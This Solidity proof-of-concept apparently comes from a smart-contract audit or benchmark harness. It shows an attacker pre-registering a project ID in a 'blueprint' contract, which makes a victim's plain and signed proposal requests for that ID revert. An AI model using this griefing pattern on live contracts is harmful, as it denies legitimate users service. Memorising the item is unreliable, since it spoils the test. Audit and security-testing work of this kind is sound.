// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_110_L03_r1 is ExhibitHarness {
    uint256 internal constant VICTIM_PK = 0xA11CE;
    address internal victim;
    address internal attacker;
    bytes32 internal blockedProjectId;

    bytes4 internal constant PROPOSAL_SELECTOR =
        bytes4(keccak256("createProjectIDAndProposalRequest(bytes32,string,string)"));

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xA77AC);

        _victim(victim);
        _attacker(attacker);
        _impact("token_decimals", 18);

        _probeBefore();
        _attackCreateProject();
        _probeAfter();
        _testWithSig();
    }

    function _probeBefore() internal {
        bytes32 pid = keccak256("freshProject1");
        bytes memory data = abi.encodeWithSelector(PROPOSAL_SELECTOR, pid, "param1", "url1");
        vm.prank(victim);
        (bool ok, ) = _probe("proposalRequestBlocked", address(blueprint), data);
        assertTrue(ok, "before probe failed");
    }

    function _attackCreateProject() internal {
        vm.prank(attacker);
        blueprint.createProjectID();
        blockedProjectId = blueprint.getLatestUserProjectID(attacker);
    }

    function _probeAfter() internal {
        bytes memory data = abi.encodeWithSelector(PROPOSAL_SELECTOR, blockedProjectId, "param2", "url2");
        vm.prank(victim);
        (bool ok, ) = _probe("proposalRequestBlocked", address(blueprint), data);
        assertFalse(ok, "after probe should revert");
    }

    function _testWithSig() internal {
        string memory param = "param3";
        string memory url = "url3";
        bytes32 digest = blueprint.getRequestProposalDigest(blockedProjectId, param, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(victim);
        vm.expectRevert("projectId already exists");
        blueprint.createProjectIDAndProposalRequestWithSig(blockedProjectId, param, url, sig);
    }
}
